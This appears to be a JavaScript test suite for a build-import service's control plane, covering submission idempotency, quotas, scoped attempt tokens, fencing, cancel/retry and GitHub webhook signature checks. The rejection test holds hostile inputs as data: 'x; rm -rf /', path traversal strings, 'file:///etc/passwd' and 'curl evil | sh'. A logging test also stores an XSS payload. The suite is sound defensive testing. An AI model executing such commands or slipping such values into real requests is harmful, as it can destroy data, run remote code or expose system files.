// SPDX-License-Identifier: AGPL-3.0-only OR LicenseRef-UEL
// Copyright (C) 2026 And The Next GmbH - https://userland.run
//
// Control-plane tests: API, idempotency, quota, leases/fencing, executor
// object scoping, GitHub webhook. Run: node --test factory/test/

import { test } from "node:test";
import assert from "node:assert/strict";
import { createHmac } from "node:crypto";
import { handle, workflowInstanceId } from "../src/api.mjs";
import * as db from "../src/db.mjs";
import { mintAttemptToken, verifyAttemptToken } from "../src/auth.mjs";
import { makeEnv, req, sha256 } from "./helpers.mjs";

const submit = (env, body, headers) => handle(req("POST", "/v1/imports", { token: env._operatorToken, body, headers }), env);
const SRC = { source: "github:sharkdp/fd@v10.2.0" };
const TO_REVIEW = [["submitted", "resolving"], ["resolving", "planning"], ["planning", "building"], ["building", "qualifying"], ["qualifying", "awaiting-review"]];

test("submission returns 202 with a durable id and starts exactly one workflow", async () => {
  const env = makeEnv();
  const res = await submit(env, SRC);
  assert.equal(res.status, 202);
  const j = await res.json();
  assert.match(j.id, /^[0-9a-f]{16}$/);
  assert.equal(j.status, "submitted");
  assert.equal(j.statusUrl, `/v1/imports/${j.id}`);
  assert.equal(env.IMPORT.calls.filter((c) => c.op === "create").length, 1);
  assert.equal(env.IMPORT.calls[0].id, workflowInstanceId(j.id, 1));
});

test("a duplicate submission reuses the job: no second workflow, no second quota charge", async () => {
  const env = makeEnv();
  const a = await (await submit(env, SRC)).json();
  const b = await (await submit(env, { source: "github:SharkDP/FD@v10.2.0" })).json(); // same after normalization
  assert.equal(b.id, a.id);
  assert.equal(b.reused, true);
  assert.equal(env.IMPORT.calls.filter((c) => c.op === "create").length, 1);
  const q = await env.DB.prepare("SELECT imports FROM quota WHERE actor = 'alice'").first();
  assert.equal(q.imports, 1);
});

test("different targets or idempotency key are different jobs", async () => {
  const env = makeEnv();
  const a = await (await submit(env, SRC)).json();
  const b = await (await submit(env, { ...SRC, targets: ["wasm32-wasip1"] })).json();
  const c = await (await submit(env, SRC, { "idempotency-key": "run-2" })).json();
  assert.notEqual(a.id, b.id);
  assert.notEqual(a.id, c.id);
});

test("writes require an operator token", async () => {
  const env = makeEnv();
  assert.equal((await handle(req("POST", "/v1/imports", { body: SRC }), env)).status, 401);
  assert.equal((await handle(req("POST", "/v1/imports", { token: "wrong", body: SRC }), env)).status, 401);
  assert.equal((await handle(req("GET", "/v1/apps"), env)).status, 401);
  assert.equal(env.IMPORT.calls.length, 0);
});

test("privileged or malformed submissions are rejected", async () => {
  const env = makeEnv();
  for (const body of [
    { source: "https://github.com/a/b" }, { source: "github:a/b", targets: ["x86_64-linux"] }, { source: "github:a/b", policy: "anything-goes" },
    { source: "github:a/b", entrypoint: "x; rm -rf /" }, { source: "github:a/b", goPackage: "../../etc" }, { source: "github:a/b", fixtures: { "../x": "AA==" } },
    { source: "file:///etc/passwd" }, { source: "github:a/b", targets: [] },
  ]) assert.equal((await submit(env, body)).status, 400, JSON.stringify(body));
  assert.equal((await handle(req("POST", "/v1/imports", { token: env._operatorToken, body: "{not json" }), env)).status, 400);
  // Options the API does not know (commands, env, image) are ignored, never honoured.
  const j = await (await submit(env, { ...SRC, command: "curl evil | sh", env: { SECRET: "x" }, image: "evil/image" })).json();
  const row = await db.getImport(env.DB, j.id);
  assert.ok(!/curl|SECRET|evil/.test(row.options_json));
});

test("the daily budget stops admission, per actor and globally", async () => {
  const env = makeEnv({ DAILY_IMPORTS_PER_ACTOR: "2", DAILY_IMPORTS_GLOBAL: "50" });
  assert.equal((await submit(env, { source: "cargo:a" })).status, 202);
  assert.equal((await submit(env, { source: "cargo:b" })).status, 202);
  const res = await submit(env, { source: "cargo:c" });
  assert.equal(res.status, 429);
  assert.equal((await res.json()).error.code, "budget-exhausted");
  assert.equal(env.IMPORT.calls.filter((c) => c.op === "create").length, 2);
  const g = makeEnv({ DAILY_IMPORTS_PER_ACTOR: "20", DAILY_IMPORTS_GLOBAL: "1" });
  assert.equal((await submit(g, { source: "cargo:a" })).status, 202);
  assert.equal((await submit(g, { source: "cargo:b" })).status, 429);
  // a refused admission does not consume the actor's own budget
  assert.equal((await g.DB.prepare("SELECT imports FROM quota WHERE actor = 'alice'").first()).imports, 1);
});

test("inline fixtures are stored content-addressed and are part of the job identity", async () => {
  const env = makeEnv();
  const tests = [{ id: "t", argv: ["fd", "x", "/in"], fixtures: [{ from: "a.txt", to: "/in/a.txt" }] }];
  const data = Buffer.from("hello\n");
  const a = await (await submit(env, { ...SRC, tests, fixtures: { "a.txt": data.toString("base64") } })).json();
  assert.ok(env.STAGING.objects.has(`fixtures/${sha256(data)}`));
  const b = await (await submit(env, { ...SRC, tests, fixtures: { "a.txt": Buffer.from("other\n").toString("base64") } })).json();
  assert.notEqual(a.id, b.id);
});

async function scheduled(env, kind = "build") {
  const j = await (await submit(env, SRC)).json();
  const attemptId = `${j.id}-b0-g1`;
  await db.scheduleAttempt(env.DB, { id: attemptId, importId: j.id, kind, target: "wasm32-wasip1", strategy: "rust", buildKey: "k", fencing: 1 }, 600);
  const token = await mintAttemptToken(env, attemptId, 1, 600);
  return { importId: j.id, attemptId, token };
}
const result = (attemptId, fencing = 1, extra = {}) => ({ schema: 1, attemptId, fencing, kind: "build", status: "built", artifactSha256: "a".repeat(64), logKey: `attempts/${attemptId}/log`, ...extra });

test("an executor result is accepted once; duplicates and stale fencing tokens change nothing", async () => {
  const env = makeEnv();
  const { importId, attemptId, token } = await scheduled(env);
  const post = (r, t = token) => handle(req("POST", `/internal/attempts/${attemptId}/result`, { token: t, body: r }), env);
  assert.equal((await (await post(result(attemptId))).json()).outcome, "accepted");
  assert.equal((await db.getAttempt(env.DB, attemptId)).status, "built");
  assert.equal(env.IMPORT.calls.filter((c) => c.op === "sendEvent" && c.type === "attempt-result").length, 1);
  // duplicate callback: acknowledged, but the recorded outcome is unchanged
  assert.equal((await (await post(result(attemptId, 1, { status: "failed", artifactSha256: "b".repeat(64) }))).json()).outcome, "duplicate");
  const a = await db.getAttempt(env.DB, attemptId);
  assert.equal(a.status, "built");
  assert.equal(a.artifact_sha256, "a".repeat(64));
  assert.equal(env.IMPORT.calls.filter((c) => c.op === "sendEvent").length, 1);
  // a result claiming another fencing token than the token carries
  assert.equal((await post(result(attemptId, 2))).status, 409);
  // after a retry bumps the generation, an attempt of the old generation is stale
  await env.DB.prepare("UPDATE imports SET generation = 2 WHERE id = ?").bind(importId).run();
  const a2 = `${importId}-b1-g1`;
  await db.scheduleAttempt(env.DB, { id: a2, importId, kind: "build", fencing: 1 }, 600);
  const t2 = await mintAttemptToken(env, a2, 1, 600);
  const res = await handle(req("POST", `/internal/attempts/${a2}/result`, { token: t2, body: result(a2) }), env);
  assert.equal(res.status, 409);
  assert.equal((await db.getAttempt(env.DB, a2)).status, "scheduled");
});

test("attempt tokens are scoped to one attempt and expire", async () => {
  const env = makeEnv();
  const { attemptId, token } = await scheduled(env);
  assert.equal((await handle(req("POST", `/internal/attempts/other-attempt/result`, { token, body: result("other-attempt") }), env)).status, 401);
  assert.equal((await handle(req("POST", `/internal/attempts/${attemptId}/result`, { body: result(attemptId) }), env)).status, 401);
  assert.equal((await handle(req("POST", `/internal/attempts/${attemptId}/result`, { token: env._operatorToken, body: result(attemptId) }), env)).status, 401);
  assert.equal(await verifyAttemptToken(env, token, Math.floor(Date.now() / 1000) + 601), null);
  assert.equal(await verifyAttemptToken(env, token.replace(/\.1\./, ".2.")), null);
  // an attempt token is not an operator token
  assert.equal((await handle(req("GET", "/v1/apps", { token }), env)).status, 401);
});

test("a build attempt can only write its own objects and hash-verified candidates", async () => {
  const env = makeEnv();
  const { attemptId, token } = await scheduled(env, "build");
  const put = (key, body) => handle(req("PUT", `/internal/attempts/${attemptId}/objects/${key}`, { token, body }), env);
  const bytes = new TextEncoder().encode("artifact-bytes");
  assert.equal((await put(`candidates/${sha256(bytes)}`, bytes)).status, 200);
  assert.equal((await put(`candidates/${"0".repeat(64)}`, bytes)).status, 422);   // content must hash to its key
  assert.equal((await put(`attempts/${attemptId}/log`, bytes)).status, 200);
  assert.equal((await put(`attempts/someone-else/log`, bytes)).status, 403);
  assert.equal((await put(`reports/x.json`, bytes)).status, 403);                  // cannot write a report or verdict
  assert.equal((await put(`fixtures/${sha256(bytes)}`, bytes)).status, 403);
  assert.equal((await put(`locks/x`, bytes)).status, 403);
  // a build attempt cannot read other candidates; it can read fixtures
  await env.STAGING.put(`fixtures/${"c".repeat(64)}`, bytes);
  const get = (key) => handle(req("GET", `/internal/attempts/${attemptId}/objects/${key}`, { token }), env);
  assert.equal((await get(`fixtures/${"c".repeat(64)}`)).status, 200);
  assert.equal((await get(`candidates/${sha256(bytes)}`)).status, 403);
  assert.equal((await get(`attempts/${attemptId}/log`)).status, 403);
});

test("a qualify attempt can read candidates but cannot write one", async () => {
  const env = makeEnv();
  const { attemptId, token } = await scheduled(env, "qualify");
  const bytes = new TextEncoder().encode("artifact-bytes");
  await env.STAGING.put(`candidates/${sha256(bytes)}`, bytes);
  assert.equal((await handle(req("GET", `/internal/attempts/${attemptId}/objects/candidates/${sha256(bytes)}`, { token }), env)).status, 200);
  assert.equal((await handle(req("PUT", `/internal/attempts/${attemptId}/objects/candidates/${sha256(bytes)}`, { token, body: bytes }), env)).status, 403);
});

test("an expired lease becomes a classified retryable failure, never success", async () => {
  const env = makeEnv();
  const { importId, attemptId } = await scheduled(env);
  await db.markAttemptRunning(env.DB, attemptId, 1);
  assert.deepEqual(await db.expireLeases(env.DB, importId), []);                   // lease still valid
  const later = new Date(Date.now() + 3600_000).toISOString();
  assert.deepEqual(await db.expireLeases(env.DB, importId, later), [attemptId]);
  const a = await db.getAttempt(env.DB, attemptId);
  assert.equal(a.status, "failed");
  assert.equal(a.failure_class, "executor");
  assert.equal(a.retryable, 1);
  // the late callback after the lease was reconciled does not resurrect it
  assert.equal(await db.recordAttemptResult(env.DB, result(attemptId)), "duplicate");
  assert.equal((await db.getAttempt(env.DB, attemptId)).status, "failed");
});

test("state transitions are conditional and only along legal edges", async () => {
  const env = makeEnv();
  const j = await (await submit(env, SRC)).json();
  assert.equal(await db.transition(env.DB, j.id, "submitted", "resolving"), true);
  assert.equal(await db.transition(env.DB, j.id, "submitted", "resolving"), false); // replayed step: no-op
  assert.equal(await db.transition(env.DB, j.id, "resolving", "published"), false); // illegal edge
  assert.equal(await db.transition(env.DB, j.id, "resolving", "planning", { name: "fd", version: "10.2.0" }), true);
  const row = await db.getImport(env.DB, j.id);
  assert.equal(row.status, "planning");
  assert.equal(row.name, "fd");
});

test("cancel revokes outstanding attempts and terminates the workflow; retry needs a retryable state", async () => {
  const env = makeEnv();
  const { importId, attemptId, token } = await scheduled(env);
  const res = await handle(req("POST", `/v1/imports/${importId}/cancel`, { token: env._operatorToken }), env);
  assert.equal(res.status, 202);
  assert.equal((await res.json()).status, "canceled");
  assert.equal((await db.getAttempt(env.DB, attemptId)).status, "canceled");
  assert.ok(env.IMPORT.calls.some((c) => c.op === "terminate"));
  // the canceled attempt's callback is now stale (generation was bumped)
  assert.equal((await handle(req("POST", `/internal/attempts/${attemptId}/result`, { token, body: result(attemptId) }), env)).status, 409);
  assert.equal((await handle(req("POST", `/v1/imports/${importId}/cancel`, { token: env._operatorToken }), env)).status, 409);
  // retry re-opens it under a new generation and starts a new workflow instance
  const r = await handle(req("POST", `/v1/imports/${importId}/retry`, { token: env._operatorToken }), env);
  assert.equal(r.status, 202);
  const row = await db.getImport(env.DB, importId);
  assert.equal(row.status, "submitted");
  assert.equal(row.generation, 3);
  assert.ok(env.IMPORT.instances.has(workflowInstanceId(importId, 3)));
  // a deterministic failure is not retryable
  await env.DB.prepare("UPDATE imports SET status = 'failed', failure_class = 'compile-error' WHERE id = ?").bind(importId).run();
  assert.equal((await handle(req("POST", `/v1/imports/${importId}/retry`, { token: env._operatorToken }), env)).status, 409);
  await env.DB.prepare("UPDATE imports SET status = 'incompatible' WHERE id = ?").bind(importId).run();
  assert.equal((await handle(req("POST", `/v1/imports/${importId}/retry`, { token: env._operatorToken }), env)).status, 409);
});

test("status, report and logs are served to operators only", async () => {
  const env = makeEnv();
  const { importId, attemptId } = await scheduled(env);
  await env.STAGING.put(`reports/${importId}.json`, JSON.stringify({ app: "fd" }));
  await env.STAGING.put(`reports/${importId}.md`, "# Import report: fd");
  await db.setImportFields(env.DB, importId, { report_key: `reports/${importId}.json` });
  await env.STAGING.put(`attempts/${attemptId}/log`, "<script>alert(1)</script> build log");
  await env.DB.prepare("UPDATE attempts SET log_key = ? WHERE id = ?").bind(`attempts/${attemptId}/log`, attemptId).run();
  const get = (p, t = env._operatorToken) => handle(req("GET", p, { token: t }), env);
  const st = await (await get(`/v1/imports/${importId}`)).json();
  assert.equal(st.attempts.length, 1);
  assert.equal((await (await get(`/v1/imports/${importId}/report`)).json()).app, "fd");
  assert.match(await (await get(`/v1/imports/${importId}/report?format=md`)).text(), /Import report/);
  const log = await get(`/v1/imports/${importId}/logs?attempt=${attemptId}`);
  assert.equal(log.headers.get("content-type"), "text/plain; charset=utf-8");     // untrusted log is never HTML
  assert.equal(log.headers.get("x-content-type-options"), "nosniff");
  assert.equal((await get(`/v1/imports/${importId}`, null)).status, 401);
  assert.equal((await get(`/v1/imports/zzzz`)).status, 400);
  assert.equal((await get(`/v1/imports/${"0".repeat(16)}`)).status, 404);
});

test("a verified merge webhook queues the release; anything unverified is refused", async () => {
  const env = makeEnv();
  const j = await (await submit(env, SRC)).json();
  for (const [f, t] of TO_REVIEW) assert.equal(await db.transition(env.DB, j.id, f, t), true);
  const payload = (over = {}) => JSON.stringify({
    action: "closed", repository: { full_name: "userland-run/catalog" }, sender: { login: "bob" },
    pull_request: { merged: true, merge_commit_sha: "f".repeat(40), merged_by: { login: "bob" }, head: { ref: `factory/${j.id}` }, base: { ref: "main" } }, ...over,
  });
  const sign = (body, secret = env.GITHUB_WEBHOOK_SECRET) => "sha256=" + createHmac("sha256", secret).update(body).digest("hex");
  const hook = (body, sig, event = "pull_request") => handle(req("POST", "/internal/github/webhook", { body, headers: { "x-hub-signature-256": sig, "x-github-event": event } }), env);

  assert.equal((await hook(payload(), sign(payload(), "wrong-secret"))).status, 401);
  assert.equal((await hook(payload(), "")).status, 401);
  assert.equal((await db.getImport(env.DB, j.id)).status, "awaiting-review");
  // a PR in another repository does not release anything
  const other = payload({ repository: { full_name: "attacker/catalog" } });
  await hook(other, sign(other));
  assert.equal((await db.getImport(env.DB, j.id)).status, "awaiting-review");
  const body = payload();
  assert.equal((await (await hook(body, sign(body))).json()).moved, true);
  assert.equal((await db.getImport(env.DB, j.id)).status, "release-queued");
  assert.equal((await (await hook(body, sign(body))).json()).moved, false);       // redelivery is harmless
  const audit = await env.DB.prepare("SELECT event FROM audit_events WHERE import_id = ? ORDER BY id").bind(j.id).all();
  assert.deepEqual(audit.results.map((r) => r.event), ["submitted", "merged"]);
});

test("closing the PR without merging rejects the candidate", async () => {
  const env = makeEnv();
  const j = await (await submit(env, SRC)).json();
  for (const [f, t] of TO_REVIEW) await db.transition(env.DB, j.id, f, t);
  const body = JSON.stringify({ action: "closed", repository: { full_name: "userland-run/catalog" }, sender: { login: "bob" }, pull_request: { merged: false, head: { ref: `factory/${j.id}` }, base: { ref: "main" } } });
  const sig = "sha256=" + createHmac("sha256", env.GITHUB_WEBHOOK_SECRET).update(body).digest("hex");
  await handle(req("POST", "/internal/github/webhook", { body, headers: { "x-hub-signature-256": sig, "x-github-event": "pull_request" } }), env);
  assert.equal((await db.getImport(env.DB, j.id)).status, "canceled");
});
